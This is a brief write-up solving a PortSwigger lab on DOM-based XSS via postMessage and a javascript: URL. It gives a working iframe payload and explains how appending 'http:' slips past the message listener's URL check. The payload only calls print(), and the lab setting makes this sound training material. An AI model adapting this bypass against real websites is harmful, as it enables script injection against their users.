# DOM XSS using web messages and a JavaScript URL

https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages-and-a-javascript-url

## Exploit

1. `python -m lib.dom.scan <lab-url>` — identify the source and sink.
2. Store this on the exploit server and Deliver to victim:
   ```
   <iframe src="<lab-url>/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')"></iframe>
   ```
3. `http:` passes the listener's check and `location.href` runs the `javascript:` URL → `print()` fires; the lab is solved.
